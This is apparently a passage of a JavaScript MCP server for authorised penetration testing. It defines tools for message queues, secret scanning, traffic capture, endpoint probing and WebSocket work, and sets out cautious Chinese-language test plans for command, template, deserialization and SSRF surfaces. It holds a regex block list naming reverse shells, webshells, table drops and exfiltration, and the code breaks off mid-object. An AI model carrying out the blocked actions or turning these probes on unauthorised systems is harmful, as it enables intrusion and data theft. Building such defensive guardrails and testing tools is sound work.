        ssl: { type: 'boolean', default: false },
        sasl: { type: 'object' }
      },
      required: ['brokers', 'topic', 'messages']
    }
  },
  {
    name: 'kafkaConsume',
    description: 'Consume up to N messages from a Kafka topic',
    inputSchema: {
      type: 'object',
      properties: {
        brokers: { type: 'array', items: { type: 'string' } },
        topic: { type: 'string' },
        groupId: { type: 'string', description: 'Consumer group (default: random)' },
        maxMessages: { type: 'number', default: 10 },
        fromBeginning: { type: 'boolean', default: true },
        timeout: { type: 'number', default: 8000 },
        ssl: { type: 'boolean', default: false },
        sasl: { type: 'object' }
      },
      required: ['brokers', 'topic']
    }
  },
  {
    name: 'amqpPublish',
    description: 'Publish a message to a RabbitMQ exchange/queue (AMQP 0-9-1)',
    inputSchema: {
      type: 'object',
      properties: {
        url: { type: 'string', description: 'amqp://user:pass@host:5672' },
        exchange: { type: 'string', default: '' },
        routingKey: { type: 'string', description: 'Queue name when exchange is empty' },
        message: { type: 'string' },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['url', 'routingKey', 'message']
    }
  },
  {
    name: 'amqpGet',
    description: 'Get a single message from a RabbitMQ queue (basic.get)',
    inputSchema: {
      type: 'object',
      properties: {
        url: { type: 'string' },
        queue: { type: 'string' },
        ack: { type: 'boolean', default: false, description: 'Ack (remove) the message' },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['url', 'queue']
    }
  },
  {
    name: 'mqttPublish',
    description: 'Publish a message to an MQTT topic',
    inputSchema: {
      type: 'object',
      properties: {
        url: { type: 'string', description: 'mqtt://host:1883 or mqtts://host:8883' },
        topic: { type: 'string' },
        message: { type: 'string' },
        qos: { type: 'number', default: 0 },
        username: { type: 'string' },
        password: { type: 'string' },
        timeout: { type: 'number', default: 8000 }
      },
      required: ['url', 'topic', 'message']
    }
  },
  {
    name: 'mqttSubscribe',
    description: 'Subscribe to an MQTT topic and collect messages for a duration',
    inputSchema: {
      type: 'object',
      properties: {
        url: { type: 'string' },
        topic: { type: 'string', default: '#' },
        durationMs: { type: 'number', default: 5000 },
        maxMessages: { type: 'number', default: 20 },
        qos: { type: 'number', default: 0 },
        username: { type: 'string' },
        password: { type: 'string' }
      },
      required: ['url']
    }
  },
  // Utilities
  {
    name: 'codec',
    description: 'Encode/decode/hash a string. encode|decode types: base64, base64url, url, hex. hash types: md5, sha1, sha256, sha512.',
    inputSchema: {
      type: 'object',
      properties: {
        action: { type: 'string', enum: ['encode', 'decode', 'hash'], default: 'encode' },
        type: { type: 'string', description: 'base64|base64url|url|hex for encode/decode; md5|sha1|sha256|sha512 for hash' },
        input: { type: 'string' }
      },
      required: ['action', 'type', 'input']
    }
  },
  {
    name: 'extractSecrets',
    description: 'Scan text (HTTP response, JS bundle, config) against a HaE-style ruleset (~38 rules across groups: Fingerprint, Maybe Vulnerability, Basic Information, Sensitive Information, Other) for secrets/fingerprints/indicators. Results grouped by rule group. Rules live in extract-rules.js (editable).',
    inputSchema: {
      type: 'object',
      properties: {
        text: { type: 'string' },
        groups: { type: 'array', items: { type: 'string' }, description: 'Optional: only run these rule groups' },
        maxPerRule: { type: 'number', default: 50, description: 'Max unique matches kept per rule' },
        maxTextLength: { type: 'number', default: 300000, description: 'Truncate input to N chars (ReDoS guard)' }
      },
      required: ['text']
    }
  },
  {
    name: 'getSensitiveHits',
    description: 'Read the sensitive-info hits collected PASSIVELY by mitmproxy-mcp (addon scans every response body in-process, zero LLM token). Returns deduplicated matches grouped by HaE rule group. Use after a recon/MITM run to pull the full picture without re-scanning.',
    inputSchema: {
      type: 'object',
      properties: {
        logPath: { type: 'string', description: 'Override path to sensitive.log. Default: $PTS_SENSITIVE_LOG or <project>/recon/mitmproxy/sensitive.log' },
        groups: { type: 'array', items: { type: 'string' }, description: 'Optional: only return these rule groups' },
        sinceIso: { type: 'string', description: 'Optional: only include hits with ts >= this ISO timestamp' },
        limit: { type: 'number', default: 0, description: 'Cap total hits returned (0 = no cap)' }
      }
    }
  },
  {
    name: 'trafficQuery',
    description: 'Query the platform traffic store (captured by mitmproxy addon → SQLite). Filter by project/host/method/status/search/contains. Returns entries with bodies (use trafficGet for full bodies + headers of a single row).',
    inputSchema: {
      type: 'object',
      properties: {
        apiBase: { type: 'string', description: 'Platform API base URL (default: http://127.0.0.1:8090)' },
        authHeader: { type: 'string', description: 'Optional. Authorization header value (e.g. "Bearer <token>"). If omitted, reads $CYBERSTRIKE_AUTH.' },
        projectId: { type: 'string' },
        host: { type: 'string' },
        method: { type: 'string', description: 'GET/POST/...' },
        statusMin: { type: 'number' },
        statusMax: { type: 'number' },
        search: { type: 'string', description: 'Substring match against path/url' },
        contains: { type: 'string', description: 'Substring match against request/response body' },
        limit: { type: 'number', default: 20 },
        offset: { type: 'number', default: 0 },
        sinceMs: { type: 'number', description: 'Only entries with started_at >= this epoch ms' }
      }
    }
  },
  {
    name: 'trafficGet',
    description: 'Fetch a single traffic row by id (includes headers + bodies, truncated to platform-configured MaxBodyBytes).',
    inputSchema: {
      type: 'object',
      properties: {
        apiBase: { type: 'string' },
        authHeader: { type: 'string' },
        id: { type: 'number' }
      },
      required: ['id']
    }
  },
  {
    name: 'trafficStats',
    description: 'Traffic store counters: total rows, with-sensitive count, db bytes vs cap, by-project and by-domain aggregates.',
    inputSchema: {
      type: 'object',
      properties: {
        apiBase: { type: 'string' },
        authHeader: { type: 'string' }
      }
    }
  },
  ...clientRegressionTools,
  {
    name: 'diffResponses',
    description: 'Diff two strings/responses: identical flag, lengths, sha256, first differing offset, and line-level only-in-A / only-in-B. Useful for auth-bypass/IDOR comparison.',
    inputSchema: {
      type: 'object',
      properties: {
        a: { type: 'string' },
        b: { type: 'string' },
        maxLines: { type: 'number', default: 40 }
      },
      required: ['a', 'b']
    }
  },
  // GraphQL
  {
    name: 'graphqlIntrospect',
    description: 'Execute GraphQL introspection query',
    inputSchema: {
      type: 'object',
      properties: {
        url: { type: 'string', description: 'GraphQL endpoint URL' },
        headers: { type: 'object' },
        method: { type: 'string', default: 'POST' }
      },
      required: ['url']
    }
  },
  // Audit
  {
    name: 'getAuditLog',
    description: 'Read cloud audit logs. Implemented: aws (CloudTrail) only. aliyun/gcp/azure are NOT implemented — call their audit APIs directly via esRequest/httpRaw with your credentials.',
    inputSchema: {
      type: 'object',
      properties: {
        provider: { type: 'string', enum: ['aws'], description: 'Cloud provider (only aws implemented)' },
        accessKey: { type: 'string' },
        secretKey: { type: 'string' },
        region: { type: 'string' },
        startTime: { type: 'string' },
        endTime: { type: 'string' },
        filter: { type: 'object' },
        limit: { type: 'number', default: 100 }
      },
      required: ['provider']
    }
  },

  // ===== Workflow Orchestration =====
  {
    name: 'batchExecuteTools',
    description: "Run MULTIPLE of THIS server's own tools in PARALLEL and collect their results. Input is a fixed list of {name,args} calls that are INDEPENDENT — no data flows between them. Use this to orchestrate this MCP's tools (httpRaw, jwtBrute, queryMySQL, grpcCall, esSearch, ...). If you need step-by-step logic (variables, if/loops, await, feeding one step's output into the next), use executeWorkflow instead.",
    inputSchema: {
      type: 'object',
      properties: {
        calls: {
          type: 'array',
          description: 'Array of tool calls, each with name and args',
          items: {
            type: 'object',
            properties: {
              name: { type: 'string', description: 'Tool name' },
              args: { type: 'object', description: 'Tool arguments' }
            },
            required: ['name', 'args']
          }
        },
        concurrency: { type: 'number', default: 3, description: 'Concurrency limit' }
      },
      required: ['calls']
    }
  },
  {
    name: 'executeWorkflow',
    description: "Run a Python script in an owned persistent local Python process (not an OS sandbox) and return ONLY the final result. The default session is private to this MCP connection; explicit nondefault session IDs continue the same task/account across connections. Use different session IDs for different identities. Timeout or in-flight cancellation leaves submitted outcomes unknown and retires that session until reconnect; no workflow is automatically replayed. Supports full logic: variables, if/for/while, await, and data flow between steps; context persists across calls via set()/get(). It has its OWN built-in helper library and does NOT call this server's MCP tools. Ideal for encrypted-site flows (sign -> request -> decrypt) and any multi-step logic. To run this server's tools in parallel instead, use batchExecuteTools.",
    inputSchema: {
      type: 'object',
      properties: {
        code: {
          type: 'string',
          description: "Python code (return the final value). Use `await` for http(). Built-in helpers (NOT this server's MCP tools): http(url,method,headers,body,timeout); sleep/delay/random/uuid/now; crypto md5/sha1/sha256/hmac; encrypt/decrypt/sign/hash; session setCookies/getCookies/setTokens/getTokens/buildHeaders/saveSession/loadSession/isSessionValid; base64Encode/base64Decode; json/jsonStringify; string upper/lower/trim/includes/replace/split/join/template; array chunk/sum/avg/unique; set/get/ctx (persistent context); log/print; file readFile/writeFile/appendFile/exists/ls."
        },
        context: {
          type: 'object',
          description: 'Context variables applied before this call; read them with get(key). Supplied keys update persistent context, omitted keys remain.',
          additionalProperties: true
        },
        sessionId: { type: 'string', default: 'default', description: 'default is private to this MCP connection. An explicit nondefault ID is a stable task/account continuation key across connections; use a separate ID for each identity.' }
      },
      required: ['code']
    }
  },
  // WebSocket Tools
  {
    name: 'websocket_connect',
    description: 'Connect to a WebSocket server and return connection ID',
    inputSchema: {
      type: 'object',
      properties: {
        url: { type: 'string', description: 'WebSocket URL (ws:// or wss://)' },
        headers: { type: 'object', description: 'Optional headers for WebSocket handshake' },
        subprotocol: { type: 'string', description: 'Optional WebSocket subprotocol' },
        connectionId: { type: 'string', description: 'Custom connection ID (default: auto-generated)' }
      },
      required: ['url']
    }
  },
  {
    name: 'websocket_send',
    description: 'Send message(s) to a WebSocket connection',
    inputSchema: {
      type: 'object',
      properties: {
        connectionId: { type: 'string', description: 'Connection ID from websocket_connect' },
        message: { type: 'string', description: 'Message to send' },
        messages: { type: 'array', items: { type: 'string' }, description: 'Multiple messages to send sequentially' }
      },
      required: ['connectionId']
    }
  },
  {
    name: 'websocket_receive',
    description: 'Receive message(s) from a WebSocket connection',
    inputSchema: {
      type: 'object',
      properties: {
        connectionId: { type: 'string', description: 'Connection ID from websocket_connect' },
        timeout: { type: 'number', description: 'Timeout in ms to wait for message (default: 5000)' },
        maxMessages: { type: 'number', description: 'Maximum number of messages to receive (default: 1)' }
      },
      required: ['connectionId']
    }
  },
  {
    name: 'websocket_list',
    description: 'List all active WebSocket connections',
    inputSchema: {
      type: 'object',
      properties: {}
    }
  },
  {
    name: 'websocket_close',
    description: 'Close a WebSocket connection',
    inputSchema: {
      type: 'object',
      properties: {
        connectionId: { type: 'string', description: 'Connection ID to close' },
        force: { type: 'boolean', description: 'Force close without waiting for close handshake' }
      },
      required: ['connectionId']
    }
  },
  {
    name: 'websocket_status',
    description: 'Get status of a WebSocket connection',
    inputSchema: {
      type: 'object',
      properties: {
        connectionId: { type: 'string', description: 'Connection ID from websocket_connect' }
      },
      required: ['connectionId']
    }
  },
  // 智能端点探测：候选由 AI 按站点特点生成，本工具只负责并发发送 + 软404校准 + 判命中（不内置字典）
  {
    name: 'probeEndpoints',
    description: 'Endpoint/content discovery from caller-supplied candidate paths, using GET/HEAD/OPTIONS without a body. Method and path names do not guarantee absence of business side effects: review repeatability before supplying candidates. Destructive-looking paths are deferred, but that heuristic is not a complete safety classifier; create/add/upload routes still require caller review. Derive paths from captured traffic, JS, visible pages and observed naming/version patterns; no built-in wordlist. Sends concurrently with rate limiting, calibrates soft-404 responses and reports status/length/redirect/soft404/hit/deferred. A hit is an endpoint response signal, not proven access or a vulnerability. Controlled write validation belongs in a separately reviewed, bounded request flow with owned objects and verified recovery.',
    inputSchema: {
      type: 'object',
      properties: {
        baseUrl: { type: 'string', description: 'Target origin, e.g. https://target.com' },
        paths: { type: 'array', items: { type: 'string' }, description: 'REQUIRED. AI-generated candidate paths derived from the site, e.g. ["/api/v1/user/list","/api/admin/export","/actuator/env","/swagger.json"]' },
        method: { type: 'string', default: 'GET', description: 'Only GET/HEAD/OPTIONS without a body; POST/PUT/DELETE/PATCH are refused. This is a method restriction, not a business read-only guarantee. Review the known normal request, repeatability and possible state changes before calling.' },
        headers: { type: 'object', description: 'Optional auth headers to probe authenticated endpoints (Authorization/Cookie)' },
        concurrency: { type: 'number', default: 5 },
        rateLimit: { type: 'number', default: 10, description: 'Per-worker requests/sec (peak ~= concurrency x rateLimit); lower it for fragile SRC targets' },
        timeout: { type: 'number', default: 15000 },
        statusAllow: { type: 'array', items: { type: 'number' }, description: 'Status codes counted as a hit; default [200,201,204,301,302,307,401,403,405]' },
        calibrate: { type: 'boolean', default: true, description: 'Soft-404 calibration: probe random non-existent paths first to filter false hits (sites that return 200 for everything)' },
        allowInsecure: { type: 'boolean', default: false },
        proxy: { type: 'object', description: 'Optional {host,port,protocol} to route via mitmproxy/Burp' }
      },
      required: ['baseUrl', 'paths']
    }
  },
];

tools.push(...serviceChangeTools);
tools.push(...businessStateTools);
tools.push(...authBoundaryTools);

// ============================================================================
// WEBSOCKET CONNECTION MANAGER
// ============================================================================

class WebSocketConnectionManager {
  constructor() {
    this.connections = new Map();
    this.messageQueues = new Map();
    this.idCounter = 0;
  }

  generateId() {
    return `ws_${Date.now()}_${++this.idCounter}`;
  }

  async connect(url, options = {}) {
    const { WebSocket } = await import('ws');
    const connectionId = options.connectionId || this.generateId();

    return new Promise((resolve, reject) => {
      const headers = options.headers || {};
      const wsOptions = { headers, handshakeTimeout: 10000 };
      let settled = false;

      if (options.subprotocol) {
        wsOptions.protocol = options.subprotocol;
      }

      const ws = new WebSocket(url, wsOptions);

      ws.on('open', () => {
        settled = true;
        this.connections.set(connectionId, {
          ws,
          url,
          createdAt: new Date().toISOString(),
          messageCount: 0
        });
        this.messageQueues.set(connectionId, []);
        resolve({ connectionId, status: 'connected', url });
      });

      ws.on('message', (data) => {
        const queue = this.messageQueues.get(connectionId);
        if (queue) {
          queue.push({
            type: 'message',
            data: data.toString(),
            timestamp: new Date().toISOString()
          });
        }
        const conn = this.connections.get(connectionId);
        if (conn) conn.messageCount++;
      });

      ws.on('error', (error) => {
        const conn = this.connections.get(connectionId);
        if (conn) {
          conn.lastError = error.message;
        }
        if (!settled) {
          settled = true;
          reject(new Error(`WebSocket error: ${error.message}`));
        }
      });

      ws.on('close', (code, reason) => {
        const conn = this.connections.get(connectionId);
        if (conn) {
          conn.closed = true;
          conn.closeCode = code;
          conn.closeReason = reason?.toString();
        }
      });

      ws.on('pong', () => {
        const conn = this.connections.get(connectionId);
        if (conn) conn.lastPong = new Date().toISOString();
      });

      // Timeout for connection
      setTimeout(() => {
        if (!settled) {
          settled = true;
          try { ws.terminate(); } catch {}
          reject(new Error('WebSocket connection timeout'));
        }
      }, 10000);
    });
  }

  send(connectionId, message) {
    const conn = this.connections.get(connectionId);
    if (!conn || conn.closed) {
      throw new Error(`Connection ${connectionId} not found or closed`);
    }

    if (conn.ws.readyState !== 1) { // OPEN = 1
      throw new Error(`Connection ${connectionId} not in OPEN state`);
    }

    conn.ws.send(message);
    return { sent: true, message: message.substring(0, 100) };
  }

  receive(connectionId, timeout = 5000, maxMessages = 1) {
    const queue = this.messageQueues.get(connectionId);
    if (!queue) {
      return Promise.reject(new Error(`Connection ${connectionId} not found`));
    }

    return new Promise((resolve) => {
      const messages = [];
      const startTime = Date.now();
      const check = () => {
        while (messages.length < maxMessages && queue.length > 0) {
          messages.push(queue.shift());
        }
        const conn = this.connections.get(connectionId);
        if (messages.length >= maxMessages || (Date.now() - startTime) >= timeout || (conn?.closed && queue.length === 0)) {
          return resolve({ connectionId, messages, count: messages.length });
        }
        setTimeout(check, 25);
      };
      check();
    });
  }

  list() {
    const list = [];
    for (const [id, conn] of this.connections) {
      list.push({
        connectionId: id,
        url: conn.url,
        status: conn.closed ? 'closed' : 'open',
        createdAt: conn.createdAt,
        messageCount: conn.messageCount,
        lastPong: conn.lastPong || null
      });
    }
    return list;
  }

  close(connectionId, force = false) {
    const conn = this.connections.get(connectionId);
    if (!conn) {
      throw new Error(`Connection ${connectionId} not found`);
    }

    if (force) {
      conn.ws.terminate();
    } else {
      conn.ws.close();
    }

    this.connections.delete(connectionId);
    this.messageQueues.delete(connectionId);
    return { closed: true, connectionId };
  }

  status(connectionId) {
    const conn = this.connections.get(connectionId);
    if (!conn) {
      return { error: `Connection ${connectionId} not found` };
    }

    return {
      connectionId,
      url: conn.url,
      status: conn.closed ? 'closed' : 'open',
      readyState: conn.ws.readyState,
      readyStateText: ['CONNECTING', 'OPEN', 'CLOSING', 'CLOSED'][conn.ws.readyState] || 'UNKNOWN',
      createdAt: conn.createdAt,
      messageCount: conn.messageCount,
      lastPong: conn.lastPong || null,
      lastError: conn.lastError || null,
      closeCode: conn.closeCode || null,
      closeReason: conn.closeReason || null
    };
  }
}

const wsManager = new WebSocketConnectionManager();

// ============================================================================
// WEBSOCKET HANDLER FUNCTIONS
// ============================================================================

async function websocketConnect(args) {
  try {
    const { url, headers, subprotocol, connectionId } = args;
    const result = await wsManager.connect(url, { headers, subprotocol, connectionId });
    return { success: true, ...result };
  } catch (error) {
    return { error: error.message };
  }
}

async function websocketSend(args) {
  try {
    const { connectionId, message, messages } = args;

    if (!connectionId) {
      return { error: 'connectionId is required' };
    }

    if (!message && !messages) {
      return { error: 'message or messages is required' };
    }

    const results = [];

    if (message) {
      results.push(wsManager.send(connectionId, message));
    }

    if (messages && Array.isArray(messages)) {
      for (const msg of messages) {
        results.push(wsManager.send(connectionId, msg));
      }
    }

    return { success: true, results };
  } catch (error) {
    return { error: error.message };
  }
}

async function websocketReceive(args) {
  try {
    const { connectionId, timeout = 5000, maxMessages = 1 } = args;

    if (!connectionId) {
      return { error: 'connectionId is required' };
    }

    const result = await wsManager.receive(connectionId, timeout, maxMessages);
    return result;
  } catch (error) {
    return { error: error.message };
  }
}

async function websocketList() {
  return { connections: wsManager.list() };
}

async function websocketClose(args) {
  try {
    const { connectionId, force = false } = args;

    if (!connectionId) {
      return { error: 'connectionId is required' };
    }

    const result = wsManager.close(connectionId, force);
    return result;
  } catch (error) {
    return { error: error.message };
  }
}

async function websocketStatus(args) {
  try {
    const { connectionId } = args;

    if (!connectionId) {
      return { error: 'connectionId is required' };
    }

    return wsManager.status(connectionId);
  } catch (error) {
    return { error: error.message };
  }
}

// ============================================================================
// WORKFLOW ENGINE CLASSES
// ============================================================================

// Pre-load modules at startup to avoid dynamic import issues
// (intentionally minimal — heavy libs load lazily inside each tool)

// ============================================================================
// ENHANCED WORKFLOW RUNNER - Owned local Python process
// ============================================================================

const workflowKernelManager = new WorkflowKernelManager({python:process.env.LANSU_APITEST_PYTHON || "python"});

// ============================================================================
// TOOL IMPLEMENTATIONS
// ============================================================================

const EXECUTION_SURFACE_RULES = [
  { surface: 'command-process', terms: ['cmd', 'exec', 'shell', 'command', 'powershell', 'bash', 'ping', 'nslookup', 'traceroute', 'convert', 'ffmpeg', 'backup', 'restore', '压缩', '诊断', '命令'], next: '检查参数/选项注入、子进程和异步 worker；只规划 canary/短时延验证。' },
  { surface: 'template-expression', terms: ['template', 'render', 'preview', 'expression', 'formula', 'spel', 'ognl', 'el ', 'jinja', 'twig', 'velocity', 'freemarker', 'thymeleaf', '规则', '模板', '表达式', '公式', '渲染', '预览'], next: '检查模板/表达式是否在服务端求值，先用无副作用算术或固定标记。' },
  { surface: 'serialization-protocol', terms: ['serialize', 'deserialize', 'binaryformatter', 'viewstate', 'yaml', 'pickle', 'hessian', 'kryo', 'amf', 'avro', 'thrift', 'dubbo', 'grpc', 'protobuf', 'objectinputstream', '反序列化', '序列化'], next: '确认格式、版本和解析器到达；只用错误类路径/版本或 DNS-only canary，不投递执行 gadget。' },
  { surface: 'file-media-conversion', terms: ['upload', 'multipart', 'image', 'pdf', 'office', 'docx', 'xlsx', 'svg', 'ocr', 'exif', 'ghostscript', 'imagemagick', 'libreoffice', 'pandoc', 'ffmpeg', 'thumbnail', 'screenshot', '转码', '缩略', '附件', '文件'], next: '追踪保存→队列→预览/转换器→回调链；只用自有最小样本和唯一 canary。' },
  { surface: 'archive-package-install', terms: ['zip', 'tar', '7z', 'archive', 'jar', 'war', 'dockerfile', 'plugin', 'theme', 'extension', 'package', 'install', 'upgrade', '插件', '主题', '解压', '安装', '升级'], next: '检查解包路径、链接、安装脚本和初始化钩子；限定自有测试目录/租户。' },
  { surface: 'data-connector', terms: ['jdbc', 'odbc', 'ldap', 'redis', 'kafka', 'rabbit', 'amqp', 'mqtt', 'datasource', 'data source', 'connect', 'sync', 'etl', '数据源', '连接测试', '同步'], next: '先按 rules/ssrf-proof-target.md 主动核查当前SRC官网SSRF专用完整URL与使用要求：found先用官方地址；confirmed_absent有依据才自控；官网不可达但原因未厘清、未登录或未核查为unresolved，不回退localhost/127.0.0.1或云元数据。已知官方设施且有实际网络失败及控制/授权依据时，可按unreachable出口用自控观察保留primary_pending_official，不确认官方验证或漏洞。连接/响应信号须核服务端实际取回和请求来源，再判断执行器。' },
  { surface: 'workflow-scheduler-ci', terms: ['workflow', 'bpmn', 'airflow', 'dolphin', 'nifi', 'kettle', 'scheduler', 'cron', 'runner', 'pipeline', 'build', 'deploy', 'job', '任务', '工作流', '调度', '构建', '部署'], next: '区分定义、发布、触发和 worker 身份；只在自有项目/测试租户运行一次 canary。' },
  { surface: 'admin-debug-management', terms: ['actuator', 'jolokia', 'jmx', 'rmi', 'jenkins', 'console', 'debug', 'diagnostic', 'terminal', 'script console', 'heapdump', '管理', '调试', '诊断', '终端'], next: '先记录未授权/低权可达和版本能力；不改生产配置、不写文件。' },
  { surface: 'agent-remote-execution', terms: ['agent', 'tool', 'code interpreter', 'notebook', 'jupyter', 'kernel', 'remote terminal', 'websocket', 'json-rpc', 'mcp', '智能体', '工具', '代码解释器'], next: '要求工具名、请求和回包的可复核证据；只调用授权自有 canary 工具。' },
  { surface: 'ssrf-management-chain', terms: ['url', 'uri', 'callback', 'webhook', 'fetch', 'proxy', 'import', 'preview', 'jolokia', 'docker', 'kubelet', 'consul', '内网', '回调', '抓取'], next: '先按 rules/ssrf-proof-target.md 主动核查当前SRC官网SSRF专用完整URL与使用要求：found先用官方地址；confirmed_absent有依据才自控；官网不可达但原因未厘清、未登录或未核查为unresolved，不回退localhost/127.0.0.1或云元数据。已知官方设施且有实际网络失败及控制/授权依据时，可按unreachable出口用自控观察保留primary_pending_official，不确认官方验证或漏洞。连接/响应信号须核服务端实际取回和请求来源，再判断执行器。' },
  { surface: 'cloud-container-control', terms: ['lambda', 'function', 'cloud run', 'serverless', 'docker', 'kubernetes', 'k8s', 'helm', 'operator', 'argocd', 'container', '云函数', '容器', '集群'], next: '验证工作负载身份和权限边界；只用沙箱/自有 namespace 的固定标记。' },
  { surface: 'async-second-order', terms: ['queue', 'consumer', 'retry', 'replay', 'review', 'publish', 'approve', 'notify', 'index', '审核', '发布', '重试', '回放', '队列', '通知', '索引'], next: '登记 producer→storage→consumer→sink 时间线；首轮无回显不能判死。' }
];

function executionText(value, max = 120000) {
  if (value == null) return '';
  let s;
  try { s = typeof value === 'string' ? value : JSON.stringify(value); } catch { s = String(value); }
  return s.length > max ? s.slice(0, max) : s;
}

function executionSurfaceInventory(args = {}) {
  const requests = Array.isArray(args.requests) ? args.requests : [];
  const artifacts = Array.isArray(args.artifacts) ? args.artifacts : [];
  const components = Array.isArray(args.components) ? args.components : [];
  const maxEvidence = Math.max(1, Math.min(20, Number(args.maxEvidencePerSurface) || 8));
  const sources = [];
  requests.forEach((r, i) => sources.push({ id: `request[${i}]`, label: `request[${i}]`, text: executionText(r) }));
  artifacts.forEach((a, i) => sources.push({ id: `artifact[${i}]`, label: a?.label || `artifact[${i}]`, text: executionText(a?.text ?? a) }));
  components.forEach((c, i) => sources.push({ id: `component[${i}]`, label: `component[${i}]`, text: executionText(c) }));
  const candidates = new Map();
  for (const rule of EXECUTION_SURFACE_RULES) {
    const evidence = [];
    for (const src of sources) {
      const lower = src.text.toLowerCase();
      for (const term of rule.terms) {
        if (lower.includes(term.toLowerCase())) {
          evidence.push({ source: src.label, source_id: src.id, signal: term });
          if (evidence.length >= maxEvidence) break;
        }
      }
      if (evidence.length >= maxEvidence) break;
    }
    if (evidence.length) {
      candidates.set(rule.surface, {
        surface: rule.surface,
        confidence: 'low',
        confidence_basis: 'keyword-only; not semantic or vulnerability confidence',
        matched_source_count: new Set(evidence.map(e => e.source_id)).size,
        requires_semantic_review: true,
        evidence,
        next: rule.next,
        status: 'candidate',
        network_requests_sent: 0
      });
    }
  }
  return {
    mode: 'analysis-only',
    input_counts: { requests: requests.length, artifacts: artifacts.length, components: components.length },
    candidate_count: candidates.size,
    candidates: [...candidates.values()],
    missing_inputs: sources.length ? [] : ['requests', 'artifacts', 'components'],
    coverage_status: 'pending',
    note: '候选仅为所给文本中的关键词线索；多个命中不证明消费者、漏洞或已测覆盖。无命中也不证明无执行面。AI 需核输入→触发→消费者与正常允许能力，执行适用的授权对照并留证。原始正文不回传，来源label应使用非敏感标识。'
  };
}

function safeExecProbePlan(args = {}) {
  const requestedSurface = String(args.surface || '').trim().toLowerCase();
  const aliases = { template: 'template-expression', connector: 'data-connector', archive: 'archive-package-install', workflow: 'workflow-scheduler-ci', agent: 'agent-remote-execution', 'ssrf-management': 'ssrf-management-chain' };
  const surface = aliases[requestedSurface] || requestedSurface;
  const supported = EXECUTION_SURFACE_RULES.map(rule => rule.surface);
  if (!supported.includes(surface)) return { error: surface ? 'unknown execution surface' : 'surface is required', mode: 'plan-only', surface, supported_surfaces: supported, network_requests_sent: 0 };
  const channel = args.channel ?? 'auto';
  if (!['auto', 'reflection', 'oast', 'timing', 'version'].includes(channel)) return { error: 'unknown observation channel', mode: 'plan-only', surface, network_requests_sent: 0 };
  const dangerous = /(reverse\s*shell|webshell|drop\s+table|delete\s+from|flushall|privileged\s+pod|write\s+file|exfil|反弹|木马|写文件|清库|特权容器)/i;
  const context = executionText(args.context, 4000);
  const blocked = context.match(dangerous)?.[0] || null;
  const common = [
    '先核实际请求、输入位置/字节、正常业务基线、触发条件和允许能力，保存 correlation id',
    '只使用自有账号、测试租户与授权对象；SSRF目的地按 rules/ssrf-proof-target.md 主动核查当前SRC官网',
    '按消费者适配最小对照并执行授权请求；计划不计已测。求值、回连、进程执行与权限突破分别留证；当前假设证据充分后停止扩大该效果',
    '记录 auth_state、worker_identity、response_ref、oast_ref 和 cleanup_ref'
  ];
  const plans = {
    'template-expression': ['优先固定算术/字符串反射；不调用文件、网络或进程 API'],
    'command-process': ['区分 shell 拼接、直接 argv/选项、PowerShell 与远程 RPC；由 AI 按准确上下文适配最小正常/变体/恢复对照，不喷通用分隔符表'],
    'serialization-protocol': ['先做版本/错误类路径确认；需要带外时仅使用 DNS-only canary'],
    'file-media-conversion': ['使用自有最小夹具和唯一标记；等待一次异步转换后停止'],
    'archive-package-install': ['限定自有测试目录；用唯一标记文件/日志确认解包或安装钩子'],
    'data-connector': [
      '先按 rules/ssrf-proof-target.md 主动核查当前SRC官网SSRF专用完整URL、使用要求和预期响应；记录found、confirmed_absent或unresolved及依据',
      'found：首探使用核实的官方SSRF专用完整URL并遵循使用要求；保留预期响应与correlation id，不以普通OAST替代',
      'confirmed_absent：只有官网已核查且有未提供专用地址的依据才使用自控canary；官网不可达但原因未厘清、未登录或未核查属于unresolved，不能回退localhost/127.0.0.1、内网或云元数据；已知官方设施且有真实连接失败记录时，按unreachable出口用有控制/授权依据的观察端推进primary_pending_official，官方验证仍待核',
      '按已核实端点的协议与使用要求规划一次连接；分别核连接信号、请求来源与实际效果，不自动确认SSRF或执行器'
    ],
    'workflow-scheduler-ci': ['用自有对象核定义、发布、触发、worker 与结果归属；正常授权脚本执行不构成漏洞；受控写需预算、恢复及异步终态'],
    'admin-debug-management': ['区分版本/元方法公开与受保护管理动作；先用允许/应拒绝对照核真实授权，不能从方法列表推执行'],
    'cloud-container-control': ['已有部署、运行身份和隔离配置即可静态审计；容器 root、挂载或能力名仅为线索。实际跨宿主验证按明确授权范围与隔离 host canary 计划，不默认读凭据或创建资源'],
    'agent-remote-execution': ['只调用已授权的固定标记工具；必须保留工具请求和回包'],
    'ssrf-management-chain': [
      '先按 rules/ssrf-proof-target.md 主动核查当前SRC官网SSRF专用完整URL、使用要求和预期响应；记录found、confirmed_absent或unresolved及依据',
      'found：首探使用核实的官方SSRF专用完整URL并遵循使用要求；保留预期响应与correlation id，不以普通OAST替代',
      'confirmed_absent：只有官网已核查且有未提供专用地址的依据才使用自控canary；官网不可达但原因未厘清、未登录或未核查属于unresolved，不能回退localhost/127.0.0.1、内网或云元数据；已知官方设施且有真实连接失败记录时，按unreachable出口用有控制/授权依据的观察端推进primary_pending_official，官方验证仍待核',
      '只规划一次有依据的读取或回调；不扫描内网、不写管理状态，HTTP状态、回显或DNS回连不自动确认SSRF',
      '按 rules/ssrf-resource-scenarios.md 区分直接URL与文件内引用：图片、PPT/PPTX、PDF、MP4或HLS依据业务核后缀、MIME、有效字节/解码与实际支持的引用；固定官方地址不擅自加.png/.ppt/.mp4',
      '继续追上传/导入后的预览、转换、查看、下载等实际消费阶段；载体获取地址与内部目的地分别记，核server/worker归因、任务及产物映射；渲染失败保留已观察HTTP请求，浏览器或桌面打开的请求不自动算服务端SSRF'
    ],
    'async-second-order': ['一次受控提交后按正常生命周期和预算只读轮询，保存 producer→consumer→结果关联；未知提交状态不重放写操作，未完成不算未执行']
  };
  const selected = plans[surface];
  const observations = {
    auto: { establishes: '尚未选择信道', requires: ['根据真实消费者与观测条件选 reflection/oast/timing/version；不能将 auto 当通用执行证明'], insufficient_for: ['tested coverage', 'RCE'] },
    reflection: { establishes: '经来源归因的输出或求值行为', requires: ['正常/变体/恢复对照及原始结果', '区分原样反射、前端/模型生成、受限求值与实际后端执行'], insufficient_for: ['任意命令执行', '未经授权能力'] },
    oast: { establishes: '经归因的 DNS/HTTP 请求行为', requires: ['每次独立标记与请求/任务关联', '排除研究者客户端、代理、安全扫描器和正常抓取器', '执行假设另需消费者或 trace 证据'], insufficient_for: ['命令执行', '反序列化', '宿主逃逸'] },
